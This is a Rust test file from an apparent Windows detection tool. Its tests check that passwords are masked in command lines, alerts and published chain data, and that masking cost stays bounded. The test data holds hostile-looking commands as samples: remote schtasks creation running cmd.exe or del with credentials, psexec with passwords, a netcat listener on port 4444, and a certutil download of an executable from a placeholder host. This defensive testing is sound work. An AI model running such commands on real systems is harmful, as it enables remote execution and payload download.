        ("schtasks /s srv /u admin /p Sonde6 /create /tn T /tr cmd.exe", "Sonde6", "/tr cmd.exe"),
        ("schtasks /create /tn ssh /tr del /s srv /u admin /p Sonde3", "Sonde3", "/tn ssh /tr del"),
        ("schtasks /create /tn xcopy /tr xcopy /ru admin /rp Sonde4", "Sonde4", "/tn xcopy"),
        ("mysql -u ssh -pSonde7 base", "Sonde7", "-u ssh"),
        ("plink -l del -pw Sonde10 srv", "Sonde10", "-l del"),
        ("cmd /c schtasks /create /tn T /tr del /s srv /u a /p Sonde8", "Sonde8", "cmd /c schtasks"),
        (r#"psexec \\srv -u admin -p Sonde5 xcopy a b /p"#, "Sonde5", "xcopy a b /p"),
        // Message d'un 4688 et raisons d'une alerte : la ligne suit « : »
        ("schtasks.exe lancé par cmd.exe : schtasks /create /tn T /tr cmd.exe /s srv /u admin /p Sonde9", "Sonde9", "lancé par cmd.exe"),
        ("tâche planifiée créée à distance : schtasks /create /tn T /tr del /s srv /u admin /p Sonde11", "Sonde11", "/tr del"),
        // Revue de #269, D3 : séparateur collé, lanceurs (start, call, psexec et ses drapeaux), échappement ^, @ de tête,
        // deux-points collé ; un outil à secret est reconnu sur n'importe quel mot, puis verrouillé jusqu'au séparateur
        ("cmd /c echo x&&schtasks /s srv /u admin /p S15", "S15", "echo x&&schtasks"),
        ("echo x|schtasks /s srv /u admin /p S20", "S20", "echo x|schtasks"),
        ("start /b schtasks /create /tn T /tr cmd.exe /s srv /u admin /p S11", "S11", "start /b schtasks"),
        ("start /min /wait schtasks /s srv /u admin /p S12", "S12", "/min /wait"),
        ("call schtasks /s srv /u admin /p S04", "S04", "call schtasks"),
        ("sch^tasks /s srv /u admin /p S05", "S05", "sch^tasks"),
        ("@schtasks /s srv /u admin /p S24", "S24", "@schtasks"),
        (r"psexec \\srv -u admin -p S13 -d schtasks /s srv2 /u admin /p S14", "S13", "-d schtasks"),
        (r"psexec \\srv -u admin -p S13 -d schtasks /s srv2 /u admin /p S14", "S14", "/u admin"),
        ("Processus créé: schtasks /create /tn T /tr cmd.exe /s srv /u admin /p S18", "S18", "Processus créé:"),
        // Verrou : « sauvegarde: » remet la tête de commande à zéro, schtasks garde ses options jusqu'au séparateur
        ("schtasks /create /tn sauvegarde: /tr del /s srv /u admin /p S19", "S19", "/tn sauvegarde:"),
        // Start-Process et saps : les arguments cités (chaîne ou tableau) sont lus comme les options de l'outil lancé
        ("Start-Process schtasks -ArgumentList '/s srv /u admin /p S30'", "S30", "-ArgumentList '/s srv /u admin /p "),
        (r#"Start-Process schtasks -ArgumentList "/s srv /u admin /p S31" -Wait"#, "S31", "-Wait"),
        ("Start-Process schtasks -ArgumentList @('/s','srv','/u','admin','/p','S32')", "S32", "@('/s','srv','/u','admin','/p','***')"),
        ("saps schtasks -ArgumentList @('/p', 'S33')", "S33", "@('/p', '***')"),
        ("start-process -FilePath schtasks.exe -ArgumentList '/create','/s','srv','/p','S34' -WindowStyle Hidden", "S34", "-WindowStyle Hidden"),
        (r#"powershell -c "Start-Process schtasks -ArgumentList '/p S35'""#, "S35", "Start-Process schtasks"),
        // Virgule dans un mot nu : jamais un séparateur (le mot de passe entier est masqué)
        ("schtasks /s srv /u admin /p pa,S36ss /f", "S36", "/p *** /f"),
    ];
    for (ligne, secret, garde) in cas {
        let m = masquer_secrets(ligne);
        assert!(!m.contains(secret), "secret encore présent : {ligne} → {m}");
        assert!(m.contains(garde), "contexte perdu : {ligne} → {m}");
        assert!(m.contains(crate::commun::MASQUE), "{m}");
        assert_eq!(masquer_secrets(&m), m, "masquage stable : {m}");
    }
    // Lignes ordinaires : inchangées
    for ligne in [r#""C:\Program Files\Mozilla Firefox\firefox.exe" -contentproc --channel=1234 -parentBuildID 2026"#,
                  r"C:\Windows\system32\svchost.exe -k netsvcs -s Schedule",
                  "net use", r"net use Z: \\srv\partage /persistent:yes", "runas /savecred /user:admin cmd.exe",
                  r#"powershell -NoProfile -Command "Get-ChildItem 'C:\Users' -Recurse""#, "https://exemple.test/a@b",
                  // Revue de #269 : /p drapeau sans valeur, -p ou -P port ; mysql -p seul demande le mot de passe
                  "xcopy a b /p", "del /p x.txt", "findstr /p motif fichier.txt", "robocopy a b /e /mir",
                  "ssh -p 22 hote", "scp -P 2222 f h:", "nc -p 4444 -l", "mysql -p base", "7z x -p archive.7z",
                  "curl -u admin https://exemple.test/", "tasklist /v", "xcopy a b /p & ssh -p 22 hote",
                  // Lanceurs : la commande lancée devient l'outil courant
                  "cmd /c xcopy a b /p", "cmd.exe /k del /p x.txt", r#"start "" ssh -p 22 hote"#,
                  r#"psexec \\srv cmd /c del /p x.txt"#, "powershell -c ssh -p 22 hote", "sshpass -f fichier ssh -p 22 hote",
                  "cmd /c echo x&&ssh -p 22 hote", "start /min /wait ssh -p 22 hote", r"psexec \\srv -accepteula -d ssh -p 22 hote",
                  "call xcopy a b /p", "echo a|findstr /p motif",
                  "Start-Process ssh -ArgumentList '-p 22 hote'", "Start-Process notepad -ArgumentList 'a.txt' -WindowStyle Hidden",
                  "Start-Process xcopy -ArgumentList @('a','b','/p')", "outil /x pa,ss"] {
        assert_eq!(masquer_secrets(ligne), ligne);
    }
    // Non ASCII : le reste intact, le secret retiré
    let m = masquer_secrets("outil-été /pass:Mötdepässe日本 «fin» \u{1F600}");
    assert!(!m.contains("Mötdepässe") && m.contains("outil-été") && m.contains("«fin» \u{1F600}"), "{m}");
    // Règle 4 : jamais de panique, quelle que soit l'entrée
    torturer_texte("net use \\\\s\\c x /user:a -p 'b c' --password=d https://u:p@h", &mut |s| {
        let _ = masquer_secrets(s);
    });
    for bord in ["", " ", "-p", "/p:", "--password=", "\"", "'", "-Password '", "net use", "net", "https://", "a://b:@", "://:@",
                 "ConvertTo-SecureString", "-Credential", "/rp \"", "é-p", "-pé"] {
        let _ = masquer_secrets(bord);
    }
}

/// Revue de #269 : `/p`, `/rp`, `-p`, `-P`, `-pw`, `-u` ne portent un secret que pour les outils listés (décision pure) ;
/// l'outil courant est remis à zéro par un séparateur de commandes
#[test]
fn masquer_secrets_options_par_outil() {
    use crate::commun::{masque_par_noms, Masque};
    assert_eq!(masque_par_noms(&["schtasks"], "/P"), Some(Masque::Suivant(None)));
    assert_eq!(masque_par_noms(&["xcopy"], "/p"), None);
    assert_eq!(masque_par_noms(&[""], "/p"), None);
    assert_eq!(masque_par_noms(&["ssh"], "-p"), None);
    assert_eq!(masque_par_noms(&["scp"], "-P"), None);
    assert_eq!(masque_par_noms(&["psexec"], "-p"), Some(Masque::Suivant(None)));
    assert_eq!(masque_par_noms(&["mysql"], "-p"), None, "-p seul : invite");
    assert_eq!(masque_par_noms(&["mysql"], "-pX"), Some(Masque::Dans(2)));
    assert_eq!(masque_par_noms(&["sqlcmd"], "-p"), None, "casse exacte : -p n'est pas -P");
    assert_eq!(masque_par_noms(&["curl"], "-u"), Some(Masque::Suivant(Some(':'))));
    assert_eq!(masque_par_noms(&["curl"], "-ua:b"), Some(Masque::Dans(4)));
    assert_eq!(masque_par_noms(&["curl"], "-ua"), None);
    assert_eq!(masque_par_noms(&["ssh"], "--password=x"), Some(Masque::Dans(11)), "formes globales pour tout outil");
    // Tête de commande (revue de #269, D2) : après un séparateur, « : », `cmd /c`, `powershell -c` ; commande d'un lanceur
    // direct : ni option, ni valeur d'option, ni poste, ni titre entre guillemets
    use crate::commun::{commande_lancee, tete_apres};
    assert!(tete_apres("cmd", "/C") && tete_apres("powershell", "-Command") && tete_apres("schtasks", "&&") && tete_apres("x", ":"));
    assert!(!tete_apres("schtasks", "/c") && !tete_apres("cmd", "cmd.exe"));
    assert!(commande_lancee("sshpass", "ssh", "Secret") && commande_lancee("start", "ssh", "\"\""));
    assert!(!commande_lancee("sshpass", "Secret", "-p") && !commande_lancee("psexec", r"\\srv", "psexec") && !commande_lancee("schtasks", "cmd.exe", "/tr"));
    // D3 : drapeaux de psexec et options de start sautés, valeurs d'options non ; « : » collé ; outils à secret
    assert!(commande_lancee("psexec", "schtasks", "-d") && commande_lancee("start", "ssh", "/wait") && commande_lancee("call", "x", "call"));
    assert!(!commande_lancee("psexec", "admin", "-u") && !commande_lancee("start", r"C:\dossier", "/d"));
    assert!(tete_apres("x", "créé:") && !tete_apres("x", "/user:") && !tete_apres("x", "C:"));
    assert!(crate::commun::outil_a_secret("schtasks") && crate::commun::outil_a_secret("plink") && !crate::commun::outil_a_secret("ssh"));
    let m = crate::commun::masquer_secrets("sqlcmd -P Secr3t & ssh -P 2222 h");
    assert!(!m.contains("Secr3t") && m.ends_with("ssh -P 2222 h"), "{m}");
}

/// A-6-1 : les alertes (alertes.json, journal, export syslog et API, notifications, SIEM) passent par `borner_alerte`, qui
/// masque les secrets des raisons et de la destination ; la décision a déjà été prise sur le texte entier
#[test]
fn alerte_bornee_secrets_masques() {
    let mut a = crate::commun::Alerte {
        raisons: "PowerShell qui télécharge du code : powershell -c New-LocalUser x -Password Hunter2Secret".into(),
        destination: "lancé par cmdkey /pass:AutreSecret9".into(),
        ..Default::default()
    };
    crate::commun::borner_alerte(&mut a);
    assert!(!a.raisons.contains("Hunter2Secret") && a.raisons.contains("PowerShell qui télécharge du code"), "{}", a.raisons);
    assert!(!a.destination.contains("AutreSecret9"), "{}", a.destination);
}

/// A-6-1 : chaînes de processus publiées dans etat.json : ligne de commande et raisons masquées dans la copie publiée ;
/// l'arbre (et l'analyse) garde la ligne entière
#[test]
fn chaines_publiees_secrets_masques() {
    let c = crate::chaines::Chaine {
        noeuds: vec![crate::chaines::NoeudChaine { ligne_commande: "net use \\\\s\\c MotSecretChaine /user:a".into(),
            raisons: "motif : schtasks /rp SecretRaison".into(), ..Default::default() }],
        ..Default::default()
    };
    let publiees = crate::moniteur::chaines_publiees(&vec![c.clone(); 40]);
    assert_eq!(publiees.len(), 30, "30 chaînes au plus");
    assert!(!publiees[0].noeuds[0].ligne_commande.contains("MotSecretChaine") && !publiees[0].noeuds[0].raisons.contains("SecretRaison"));
    assert!(c.noeuds[0].ligne_commande.contains("MotSecretChaine"), "l'original n'est pas touché");
}

/// T-20 : la copie publiée (etat.json) masque aussi la raison de chaque signal, comme `Raisons`, la garde à 90 caractères,
/// plafonne une chaîne à 300 processus (le reste compté) et met les heures en forme ; l'original n'est pas touché
#[test]
fn chaines_publiees_signaux_masques_et_plafond() {
    let noeud = crate::chaines::NoeudChaine {
        signaux: vec![crate::chaines::SignalChaine { raison: "motif : schtasks /rp SecretSignal".into(), ..Default::default() }],
        naissance_ft: 134_000_000_001_234_567, ..Default::default()
    };
    let c = crate::chaines::Chaine { noeuds: vec![noeud; 320], ..Default::default() };
    let publiees = crate::moniteur::chaines_publiees(std::slice::from_ref(&c));
    let p = &publiees[0];
    assert_eq!((p.noeuds.len(), p.noeuds_tronques), (300, 20));
    assert!(!p.noeuds[0].signaux[0].raison.contains("SecretSignal") && p.noeuds[0].signaux[0].raison.starts_with("motif"), "{}", p.noeuds[0].signaux[0].raison);
    assert!(p.noeuds[0].signaux[0].raison.chars().count() <= 90);
    assert!(p.noeuds[0].creation.ends_with(".123") && p.noeuds[0].fin.is_empty(), "{}", p.noeuds[0].creation);
    assert!(c.noeuds[0].signaux[0].raison.contains("SecretSignal") && c.noeuds.len() == 320, "l'original n'est pas touché");
}

/// Audit de #323, S323-01 : pire cas de l'auditeur (30 chaînes de 300 processus, 20 signaux chacun, champs pleins de
/// caractères échappés en JSON) : sans budget, des centaines de Mo ; avec, la partie Chaines tient dans
/// `BUDGET_CHAINES` octets, l'indicateur est levé, les signaux retirés sont comptés et la chaîne la plus scorée garde
/// ses nœuds
#[test]
fn chaines_publiees_budget_pire_cas() {
    // Guillemets : échappés en JSON (2 octets) ; caractères de contrôle de l'auditeur (6 octets) : même effet, plus lourd en test
    let x = "\"".repeat(2000);
    let signal = crate::chaines::SignalChaine { code: x.chars().take(100).collect(), heure: x.chars().take(23).collect(),
        techniques: vec![x.chars().take(9).collect(); 8], raison: x.chars().take(90).collect(), score: 1 };
    let noeud = crate::chaines::NoeudChaine { nom: x.chars().take(64).collect(), chemin: x.clone(), ligne_commande: x.chars().take(301).collect(), raisons: x.clone(),
        signaux: vec![signal; 20], ..Default::default() };
    let chaines: Vec<crate::chaines::Chaine> = (0..30).map(|i| crate::chaines::Chaine { score: 1000 - i, racine: format!("c{i}"),
        noeuds: vec![noeud.clone(); 300], ..Default::default() }).collect();
    let (publiees, tronquees) = crate::moniteur::chaines_publiees_et_troncature(&chaines);
    let taille = serde_json::to_vec(&publiees).expect("JSON").len();
    assert!(taille <= crate::chaines::BUDGET_CHAINES, "{taille} octets");
    assert!(tronquees, "indicateur de troncature");
    assert_eq!(publiees.first().map(|c| (c.racine.as_str(), c.noeuds.len())), Some(("c0", 300)), "chaîne la plus scorée : ses nœuds gardés");
    for c in &publiees {
        assert_eq!(c.noeuds.len() as u32 + c.noeuds_tronques, 300, "{}", c.racine);
        assert!(!c.noeuds.is_empty(), "tête gardée : {}", c.racine);
        assert!(c.noeuds.iter().all(|n| n.signaux.len() as u32 + n.signaux_tronques == 20), "{}", c.racine);
        assert!(c.noeuds.iter().all(|n| n.raisons.chars().count() <= 1001 && n.chemin.chars().count() <= 1025));
    }
    // Sans dépassement : rien n'est retiré, l'indicateur reste baissé
    let (petites, tronquees) = crate::moniteur::chaines_publiees_et_troncature(&chaines[..1].iter().map(|c| crate::chaines::Chaine {
        noeuds: c.noeuds.iter().take(3).cloned().collect(), ..c.clone() }).collect::<Vec<_>>());
    assert!(!tronquees && petites[0].noeuds.len() == 3 && petites[0].noeuds[0].signaux.len() == 20);
}

/// Audit de #323, S323-01 : ordre du budget : signaux d'abord, chaîne la moins scorée et dernier nœud d'abord ; puis
/// nœuds (la tête gardée, un parent avant ses enfants) ; raisons jointes et chemin publiés coupés, « … » à la fin
#[test]
fn chaines_budget_ordre_et_bornes() {
    use crate::chaines::{appliquer_budget, Chaine, NoeudChaine, SignalChaine};
    let signal = SignalChaine { raison: "r".repeat(90), ..Default::default() };
    let noeud = |pid: u32| NoeudChaine { pid, signaux: vec![signal.clone(); 5], ..Default::default() };
    let chaines: Vec<Chaine> = (0..3).map(|i| Chaine { score: 30 - i, noeuds: (0..4).map(|p| noeud(i as u32 * 10 + p)).collect(),
        ..Default::default() }).collect();
    let taille = |c: &Vec<Chaine>| serde_json::to_vec(c).expect("JSON").len();
    let mut v = chaines.clone();
    assert!(!appliquer_budget(&mut v, taille(&chaines)), "au budget : rien retiré");
    // Un peu sous la taille : seuls les signaux du dernier nœud de la dernière chaîne partent
    let mut v = chaines.clone();
    assert!(appliquer_budget(&mut v, taille(&chaines) - 10));
    assert_eq!(v[2].noeuds[3].signaux_tronques, 5);
    assert!(v[2].noeuds[..3].iter().all(|n| n.signaux.len() == 5) && v[..2].iter().all(|c| c.noeuds.iter().all(|n| n.signaux.len() == 5)));
    // Budget très bas : tous les signaux partent, puis les nœuds des chaînes les moins scorées, têtes gardées d'abord
    let mut v = chaines.clone();
    let sans_signaux: Vec<Chaine> = chaines.iter().map(|c| Chaine { noeuds: c.noeuds.iter().map(|n| NoeudChaine { signaux: vec![],
        signaux_tronques: 5, ..n.clone() }).collect(), ..c.clone() }).collect();
    assert!(appliquer_budget(&mut v, taille(&sans_signaux) - 50));
    assert!(v.iter().all(|c| c.noeuds.iter().all(|n| n.signaux.is_empty())));
    assert_eq!(v.iter().map(|c| c.noeuds.len()).collect::<Vec<_>>()[..2], [4, 4], "chaînes les plus scorées : nœuds gardés");
    assert!(v[2].noeuds.len() < 4 && v[2].noeuds.len() as u32 + v[2].noeuds_tronques == 4 && v[2].noeuds[0].pid == 20, "tête gardée");
    assert!(taille(&v) <= taille(&sans_signaux) - 50);
    // Bornes des champs déjà publiés
    assert_eq!(crate::chaines::raisons_publiees(&"a".repeat(1500)).chars().count(), 1001);
    assert!(crate::chaines::raisons_publiees(&"a".repeat(1500)).ends_with('…'));
    assert_eq!(crate::chaines::raisons_publiees("court"), "court");
    let long = Chaine { noeuds: vec![NoeudChaine { chemin: "c".repeat(5000), ..Default::default() }], ..Default::default() };
    let p = crate::chaines::chaine_publiee(&long, &|_| String::new());
    assert!(p.noeuds[0].chemin.chars().count() == 1025 && p.noeuds[0].chemin.ends_with('…'));
    // Raison d'un signal : masquée avant d'être coupée (S323-03) : un secret à cheval sur la coupe ne laisse pas son début
    let s = crate::chaines::signal_publie("", 1, "", &[], &format!("{} schtasks /rp MotDePasseTresLong", "x".repeat(70)));
    assert!(!s.raison.contains("MotDe") && s.raison.chars().count() <= 90, "{}", s.raison);
}

/// A-6-1, contrôle du source : la ligne d'un 4688 passe par `masquer_secrets` avant d'être bornée et mise dans le message ;
/// tout événement enregistré aussi (point d'entrée unique du SIEM) ; les règles PRC analysent la ligne non masquée
/// (processus.rs ne masque rien, le masquage vient après la décision, dans borner_alerte)
#[test]
fn structure_4688_et_siem_masques() {
    let siem = include_str!("siem.rs");
    let debut = siem.find("        4688 => {").expect("branche 4688");
    let branche = &siem[debut..debut + siem[debut..].find("        4697 | 7045").expect("branche suivante")];
    assert!(branche.contains(r#"let ligne = commun::masquer_secrets(&v("CommandLine"));"#), "{branche}");
    let enregistrer = &siem[siem.find("pub fn enregistrer(").unwrap()..];
    let enregistrer = &enregistrer[..enregistrer.find("\n}").unwrap()];
    assert!(enregistrer.contains("let e = preparer(e);"), "{enregistrer}");
    let preparer = &siem[siem.find("pub(crate) fn preparer(").unwrap()..];
    let preparer = &preparer[..preparer.find("\n}").unwrap()];
    assert!(preparer.contains("masquer_secrets(&e.message)") && preparer.contains("masquer_secrets(&e.destination)"), "{preparer}");
    // Les règles PRC voient la ligne non masquée : le masquage de processus.rs ne sert qu'aux copies publiées
    // (`ligne_publiee`, appelée pour l'alerte après la décision, et copies bornées de l'arbre et du cache)
    let processus = include_str!("processus.rs");
    let analyse = &processus[processus.find("pub(crate) fn alerte_processus(").unwrap()..];
    let analyse = &analyse[..analyse.find("let regle = regle_retenue(").unwrap()];
    assert!(!analyse.contains("masquer") && !analyse.contains("ligne_publiee"), "{analyse}");
    let ligne_motifs = &processus[processus.find("pub(crate) fn ligne_pour_motifs(").unwrap()..];
    assert!(!ligne_motifs[..ligne_motifs.find("\n}").unwrap()].contains("masquer"), "les motifs lisent la ligne entière");
    let moniteur = include_str!("moniteur.rs");
    let brute = &moniteur[moniteur.find("fn ajouter_alerte_brute(").unwrap()..];
    let (decisions, bornage) = (brute.find("mitre::enrichir(&mut a)").unwrap(), brute.find("commun::borner_alerte(&mut a)").unwrap());
    assert!(decisions < bornage && brute.find("apprentissage::signature(&a)").unwrap() < bornage, "décisions avant le masquage");
    assert!(bornage < brute.find("crate::export::alerte(&a)").unwrap() && bornage < brute.find("crate::siem::depuis_alerte(&a)").unwrap());
    // Chaînes d'etat.json : copie masquée et bornée (audit de #323, S323-01 : budget, avec son indicateur)
    assert!(moniteur.contains("let (chaines, chaines_tronquees) = chaines_publiees_et_troncature(&self.chaines);"));
    assert!(moniteur.contains("                chaines,\r\n                chaines_tronquees,") || moniteur.contains("                chaines,\n                chaines_tronquees,"));
    assert!(moniteur.contains("ligne_commande: origine.as_ref().and_then(processus::InfoProcessus::ligne_publiee),"));
}

/// Audit de #324, S324-01 : coût du masquage, appelé sur la ligne entière d'un 4688 (32 768 caractères au plus) dans le
/// fil de détection. Lignes piégées (`net use` répété : la boucle de `net use` reparcourait la ligne jusqu'au bout pour
/// chaque couple, 173 ms mesurés ; guillemets ; mots simples ; `net user`) : chacune sous 50 ms en release (meilleur de 5 ;
/// coût linéaire mesuré : 4 à 8 ms seul, 15 ms au plus pendant la suite parallèle ; ancienne boucle : 126 à 161 ms)
#[test]
fn masquer_secrets_cout_lineaire() {
    let pieges = [("net use", "net use ".repeat(4096)), ("net user", "net user ".repeat(3641)), ("net use Z:", "net use Z: ".repeat(2979)),
        ("guillemets", "\"a\" ".repeat(8192)), ("mots", "a ".repeat(16_384)), ("schtasks /p", "schtasks /p x ".repeat(2340))];
    let mut lents = Vec::new();
    for (nom, l) in pieges {
        let l: String = l.chars().take(32_768).collect();
        let meilleur = (0..5).map(|_| {
            let t = std::time::Instant::now();
            std::hint::black_box(crate::commun::masquer_secrets(std::hint::black_box(&l)));
            t.elapsed()
        }).min().unwrap_or_default();
        eprintln!("masquer_secrets, {nom} ({} caractères) : {meilleur:?}", l.chars().count());
        if meilleur >= std::time::Duration::from_millis(50) {
            lents.push(format!("{nom} : {meilleur:?}"));
        }
    }
    assert!(lents.is_empty(), "{lents:?}");
}

/// Audit de #324, S324-01 : la boucle de `net use` / `net user` en un seul passage masque exactement comme avant
/// (mêmes résultats avec l'ancienne boucle ; corpus de 60 000 lignes identique) : arrêt au séparateur, premier `net user`
/// de la commande compté depuis son début, lecteur et chemin réseau gardés pour `net use`
#[test]
fn masquer_net_un_seul_passage() {
    use crate::commun::masquer_secrets;
    for (i, (ligne, attendu)) in [
        (r"net use Z: \\srv\c P1 & echo a b", r"net use Z: \\srv\c *** & echo a b"),
        ("net user bob P2 & echo a b", "net user bob *** & echo a b"),
        ("net user bob P3 net user x", "net user bob *** *** *** ***"),
        (r"net use * \\srv\c /user:dom\u P4 /persistent:no", r"net use * \\srv\c /user:dom\u *** /persistent:no"),
        ("echo net use; net1.exe user a b", "echo net use; net1.exe user a ***"),
    ].into_iter().enumerate() {
        assert!(masquer_secrets(ligne) == attendu, "cas {i}");
    }
}

/// Audit du 2026-11-29, D-23 (garde de coût par compteur, pas une mesure de temps) : ligne de 32 000 caractères qui nomme tous
/// les outils à secret (les quatre lanceurs, psexec, psexec64, paexec et sshpass, cessent d'être actifs au nom suivant), puis
/// des mots nus ou cités. Les tables communes sont lues deux fois par mot au plus (un mot cité est lu, puis son contenu) ;
/// avant, une fois de plus par outil actif, pour chaque lecture. Les options d'outil examinées sont bornées à 200 par mot : le
/// total des options de la table (61) pour chaque lecture, pas la table entière par outil
#[test]
fn masquer_secrets_tables_communes_lues_une_fois_par_mot() {
    use crate::commun::{masquer_secrets, outil_a_secret, LECTURES_DES_TABLES};
    let outils = crate::commun::noms_des_outils();
    assert!(outils.len() >= 47, "témoin : {} outils", outils.len());
    assert!(outils.iter().all(|o| outil_a_secret(o)), "témoin : chaque nom est un outil à secret");
    for mot in ["a ", "-a ", "\"a\" "] {
        let l: String = format!("{} {}", outils.join(" "), mot.repeat(16_384)).chars().take(32_000).collect();
        let mots = l.split_whitespace().count() as u64;
        LECTURES_DES_TABLES.with(|x| x.set((0, 0)));
        let m = masquer_secrets(&l);
        let (communes, options) = LECTURES_DES_TABLES.with(|x| x.get());
        eprintln!("masquer_secrets, {mot:?} : {mots} mots, {communes} lectures des tables communes, {options} options examinées");
        assert!(m == l, "{mot:?} : rien à masquer");
        assert!(communes >= mots, "{mot:?} : compteur non relevé ({communes})");
        assert!(communes <= 2 * mots, "{mot:?} : {communes} lectures des tables communes pour {mots} mots");
        assert!(options < 200 * mots, "{mot:?} : {options} options examinées pour {mots} mots");
    }
}

/// D-23, non-régression (réussit avant et après) : le masque d'un mot est celui du premier outil actif qui en rend un, comme
/// avant, pour chaque outil et chaque couple d'outils ; lignes entières : mêmes sorties, texte cité compris
#[test]
fn masquer_secrets_tables_communes_meme_resultat() {
    use crate::commun::{masque_par_noms, masquer_secrets, secret_d_option, Masque};
    let outils: Vec<&str> = crate::commun::noms_des_outils().into_iter().chain([""]).collect();
    assert!(outils.len() > 47, "témoin : {} outils", outils.len());
    let mots = ["/p", "/P", "/p:x", "/P:x", "/rp", "/RP", "-p", "-P", "-px", "-Px", "-pw", "-PW", "-p:x", "-pass", "-passin", "-passout", "-k", "-K",
        "-u", "-ua:b", "-ua", "-ua:", "-u:b", "-U", "-Ua%b", "--user", "--proxy-user", "--password", "--PASSWORD=x", "--password=", "-Password:x", "-pwd",
        "-Credential", "--token=x", "-token", "pgpassword=x", "a", "-", "/", "", "é", "-é", "/pé"];
    let (mut dans, mut suivant, mut compte) = (0u32, 0u32, 0u32);
    for a in &outils {
        for b in &outils {
            for mot in mots {
                let attendu = [*a, *b, ""].into_iter().find_map(|o| secret_d_option(o, mot));
                assert_eq!(masque_par_noms(&[*a, *b], mot), attendu, "{a} {b} : {mot}");
                match attendu {
                    Some(Masque::Dans(_)) => dans += 1,
                    Some(Masque::Suivant(None)) => suivant += 1,
                    Some(Masque::Suivant(Some(_))) => compte += 1,
                    None => {}
                }
            }
        }
    }
    assert!(dans > 0 && suivant > 0 && compte > 0, "témoin : chaque forme a été comparée ({dans}, {suivant}, {compte})");
    for (i, (ligne, attendu)) in [
        ("schtasks mysql curl /p S1 -pS2 -u a:S3 \"x /rp S4\" & echo /p ok", "schtasks mysql curl /p *** -p*** -u a:*** \"x /rp ***\" & echo /p ok"),
        // Les outils d'un texte cité sont ceux d'avant lui : mysql, nommé après, n'y compte pas
        ("schtasks \"-pC3\" mysql x", "schtasks \"-pC3\" mysql x"),
        ("schtasks \"x /p A1\" mysql \"-pB2\" & \"x /p ok\"", "schtasks \"x /p ***\" mysql \"-p***\" & \"x /p ok\""),
        ("sshpass -p S5 ssh \"x -p 22\" -p 22", "sshpass -p *** ssh \"x -p 22\" -p 22"),
    ].into_iter().enumerate() {
        assert!(masquer_secrets(ligne) == attendu, "cas {i}");
    }
    let l = format!("{} /p S6 -pwS7 --password S8 \"x --token=S9\"", crate::commun::noms_des_outils().join(" "));
    let m = masquer_secrets(&l);
    assert!(!["S6", "S7", "S8", "S9"].iter().any(|x| m.contains(x)), "un secret reste lisible");
}

/// Secret des essais « masquer avant de couper » : aucun de ses morceaux de 3 caractères n'apparaît ailleurs dans les
/// lignes d'essai
pub(crate) const SECRET_COUPE: &str = "Zq7Xw9Kp4Lm2Vb8N";

/// Ligne `tete`, puis `avant` (début d'adresse « https://admin: », option « -Password »…), le secret et `apres` ; un
/// bourrage place le secret pour qu'une coupe à `coupe` caractères en garde les 5 premiers caractères (avant le « @ »
/// d'une adresse, au milieu de la valeur d'une option)
pub(crate) fn ligne_coupee(tete: &str, coupe: usize, avant: &str, apres: &str) -> String {
    let n = coupe.saturating_sub(tete.chars().count() + 1 + avant.chars().count() + 5);
    let l = format!("{tete} {}{avant}{SECRET_COUPE}{apres}", "x".repeat(n));
    assert!(l.chars().take(coupe).collect::<String>().ends_with(&SECRET_COUPE[..5]), "bourrage, coupe à {coupe}");
    l
}

/// Un morceau du secret (3 caractères ou plus) se lit-il dans `texte` ?
pub(crate) fn fuite_du_secret(texte: &str) -> bool {
    (0..SECRET_COUPE.len() - 2).any(|i| texte.contains(&SECRET_COUPE[i..i + 3]))
}

/// Secrets à cheval sur une coupe : adresse coupée avant le « @ », valeur d'option coupée
const SECRETS_A_CHEVAL: &[(&str, &str)] = &[(" https://admin:", "@exemple.test/f.exe sortie.exe"), (" -Password ", " -Force"),
    (" -Password:", " -Force"), (" /pass:", " /x"), (" --password=", " --verbose")];

/// Prérelecture de #323 (A-6-1, défaut préexistant) : la ligne d'une alerte PRC est coupée à 300 caractères. Coupée AVANT
/// d'être masquée, une adresse `https://admin:motdepasse@hôte` coupée avant le « @ » n'était plus reconnue et son mot de
/// passe partait en clair (alertes.json, SIEM, API) : le masquage se fait sur la ligne entière, la coupe ensuite. La
/// valeur coupée d'une option (-Password, /pass:) restait masquée (non-régression). Chaque position de coupe autour du
/// secret est essayée
#[test]
fn alerte_processus_masque_avant_de_couper() {
    let certutil = r"C:\Windows\System32\certutil.exe";
    for (i, (avant, apres)) in SECRETS_A_CHEVAL.iter().enumerate() {
        let ligne = ligne_coupee("certutil.exe -urlcache -split -f", 300, avant, apres);
        let mut a = crate::processus::alerte_processus(1234, &info_processus_test(certutil, &ligne)).expect("PRC-003");
        assert_eq!(a.regle, "PRC-003");
        assert!(!fuite_du_secret(&a.raisons), "secret dans l'alerte, cas {i}");
        crate::commun::borner_alerte(&mut a);
        assert!(!fuite_du_secret(&a.raisons) && a.raisons.contains("certutil.exe -urlcache") && a.raisons.ends_with('…'), "cas {i}, {} caractères", a.raisons.chars().count());
    }
    // Toute position de coupe, du début de l'adresse à la fin du secret
    for coupe in 280..=300 + SECRET_COUPE.len() {
        let ligne = format!("certutil.exe -urlcache -split -f {} https://admin:{SECRET_COUPE}@exemple.test/f.exe s.exe", "x".repeat(coupe - 60));
        let mut a = crate::processus::alerte_processus(1, &info_processus_test(certutil, &ligne)).expect("PRC-003");
        crate::commun::borner_alerte(&mut a);
        assert!(!fuite_du_secret(&a.raisons), "coupe {coupe}");
    }
}

/// Même défaut, copies bornées d'un 4688 : la copie pour l'arbre des chaînes (1 024 caractères) et le cache des
/// processus (8 192, origine des connexions publiée dans etat.json). La copie publiable est masquée sur la ligne entière,
/// puis coupée ; la détection garde la ligne non masquée ; une ligne prêtée par le cache garde sa copie masquée
#[test]
fn copies_bornees_4688_masquees_avant_de_couper() {
    use crate::processus::{copie_pour_arbre, info_depuis_4688, info_pour_cache, Creation4688, InfoProcessus, LIGNE_ARBRE, LIGNE_CACHE};
    for (i, (avant, apres)) in SECRETS_A_CHEVAL.iter().enumerate() {
        let ligne = ligne_coupee("outil.exe", LIGNE_ARBRE, avant, apres);
        let c = Creation4688 { pid: 10, image: r"C:\O\outil.exe".into(), ligne_commande: Some(ligne), ppid: None, parent_image: None, heure: None };
        // Ligne masquée une seule fois par 4688 (S324-01), comme `traiter_4688`
        let masquee = c.ligne_commande.as_deref().map(crate::commun::masquer_secrets);
        let l = copie_pour_arbre(&c, masquee.as_deref()).ligne_commande.expect("ligne");
        assert!(!fuite_du_secret(&l) && l.chars().count() <= LIGNE_ARBRE && l.starts_with("outil.exe"), "arbre, cas {i}, {} caractères", l.chars().count());
        let ligne = ligne_coupee("outil.exe", LIGNE_CACHE, avant, apres);
